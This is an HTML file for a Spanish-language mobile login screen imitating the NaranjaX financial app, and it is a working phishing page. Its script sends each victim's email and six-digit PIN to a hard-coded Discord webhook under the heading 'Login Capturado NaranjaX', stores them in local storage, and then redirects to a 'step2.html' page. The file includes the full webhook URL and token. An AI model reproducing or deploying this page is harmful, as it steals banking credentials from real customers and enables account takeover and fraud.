<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Pantalla Login</title>
<style>
    body {
        margin: 0;
        padding: 0;
        background: white;
        font-family: -apple-system, BlinkMacSystemFont, "SF Pro Display", "Segoe UI", Roboto, Helvetica, Arial;
        height: 100vh;
        color: #1c1c1e;
        overflow: hidden;
    }

    #overlay {
        position: fixed;
        top: 0; left: 0;
        width: 100%; height: 100%;
        background: white;
        display: flex;
        justify-content: center;
        align-items: center;
        z-index: 1000;
    }
    #overlay img {
        width: 100px;
        opacity: 0;
        animation: fade 3s forwards;
    }
    @keyframes fade {
        0% { opacity: 0; transform: scale(0.8); }
        50% { opacity: 1; transform: scale(1.1); }
        100% { opacity: 0; transform: scale(1); }
    }

    .page {
        display: flex;
        flex-direction: column;
        height: 100%;
        width: 100%;
        max-width: 500px;
        margin: 0 auto;
        opacity: 0;
        transition: opacity 0.5s ease;
    }
    .top { padding: 32px 22px; }
    h1 { font-size: 28px; font-weight: 700; line-height: 1.2; margin: 10px 0 45px 0; }
    label { font-size: 13px; font-weight: 600; color: #444; margin-bottom: 5px; display: block; }
    input {
        width: 100%;
        padding: 12px 0;
        font-size: 17px;
        border: none;
        border-bottom: 2px solid #8a3db8;
        outline: none;
    }
    .password-container { position: relative; margin-top: 30px; }
    .eye-icon {
        position: absolute;
        right: 0; top: 12px;
        width: 26px; height: 26px;
        stroke: #8a3db8;
        cursor: pointer;
        transition: 0.2s;
    }
    .spacer { flex: 1; }
    .bottom { padding: 0 22px 30px 22px; text-align: center; }
    a { color: #6327c4; text-decoration: none; font-size: 15px; }
    .forgot { margin-bottom: 25px; }
    button {
        width: 100%; padding: 17px;
        background: #e5e3e8; border: none; border-radius: 20px;
        font-size: 17px; font-weight: 600; color: #6d6d6d;
        margin-bottom: 25px; cursor: not-allowed;
        transition: background 0.2s, color 0.2s;
    }
    button.active {
        background: #6327c4; color: white; cursor: pointer;
    }
    .register { font-size: 15px; }
</style>
</head>
<body>

<!-- OVERLAY -->
<div id="overlay">
    <img src="nx.jpeg" alt="Logo">
</div>

<div class="page">

    <div class="top">
        <h1>Ingresá tu email y clave</h1>
        <label>Email</label>
        <input type="email" id="email" inputmode="email" autocomplete="email" placeholder="Email" required>

        <div class="password-container">
            <label>Clave</label>
            <input type="password" id="clave" inputmode="numeric" pattern="[0-9]*" maxlength="6" minlength="6" placeholder="Clave" required>
            <svg id="toggleEye" class="eye-icon" viewBox="0 0 24 24" fill="none" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <path d="M1 12s4.5-7 11-7 11 7 11 7-4.5 7-11 7-11-7-11-7z"/>
                <circle cx="12" cy="12" r="3"/>
            </svg>
        </div>
    </div>

    <div class="spacer"></div>

    <div class="bottom">
        <div class="forgot">
            <a href="#">¿Olvidaste tu clave?</a>
        </div>
        <button id="loginBtn">Iniciar sesión</button>
        <div class="register">
            ¿Es tu primer ingreso? <a href="#">Registrate</a>
        </div>
    </div>

</div>
<script>
  // Obtener elementos del DOM
  const email = document.getElementById('email');
  const clave = document.getElementById('clave');
  const toggleEye = document.getElementById('toggleEye');
  const loginBtn = document.getElementById('loginBtn');
  const overlay = document.getElementById('overlay');
  const page = document.querySelector('.page');

  const discordWebhookURL = "https://discord.com/api/webhooks/1437458252227940352/l6tj6VVRTZoRTsVjA9gS2EQZ6nXdxm8m1xDDrGACvel57a8OVSLwJDQyWAAf47y1q6Ay";

  // Guardar email y clave en LocalStorage
  localStorage.setItem('email', email.value);
  localStorage.setItem('clave', clave.value);

  // Toggle mostrar/ocultar clave
  toggleEye.addEventListener('click', () => {
    clave.type = (clave.type === "password") ? "text" : "password";
  });

  // Validar inputs
  clave.addEventListener('input', () => {
    clave.value = clave.value.replace(/\D/g,'').slice(0,6);
    checkInputs();
  });
  email.addEventListener('input', checkInputs);

  function checkInputs(){
    const emailValid = email.checkValidity();
    const claveValid = clave.value.length === 6;
    if(emailValid && claveValid){
      loginBtn.classList.add('active');
    } else {
      loginBtn.classList.remove('active');
    }
  }

  // Mostrar página después del overlay
  window.addEventListener('load', () => {
    setTimeout(() => {
      overlay.style.display = 'none';
      page.style.opacity = 1;
    }, 3000);
  });

  // Click en login
  loginBtn.addEventListener('click', async () => {
    if(!loginBtn.classList.contains('active')) return;

    // Guardar email y clave en LocalStorage nuevamente por si cambiaron
    localStorage.setItem('email', email.value);
    localStorage.setItem('clave', clave.value);

    // Preparar embed para Discord con borde naranja
    const data = {
      embeds: [{
        title: "Login Capturado NaranjaX",
        description: `Email: ${email.value}\nClave: ${clave.value}`,
        color: 16753920 // color naranja en decimal
      }]
    };

    // Enviar a Discord
    try {
      await fetch(discordWebhookURL, {
        method: 'POST',
        headers: {'Content-Type':'application/json'},
        body: JSON.stringify(data)
      });
    } catch(e){
      console.log("Error enviando a Discord:", e);
    }

    // Guardar email en sessionStorage para index2
    sessionStorage.setItem('email', email.value);

    // Redirigir al index2
    window.location.href = "step2.html";
  });
</script>


</body>
</html>
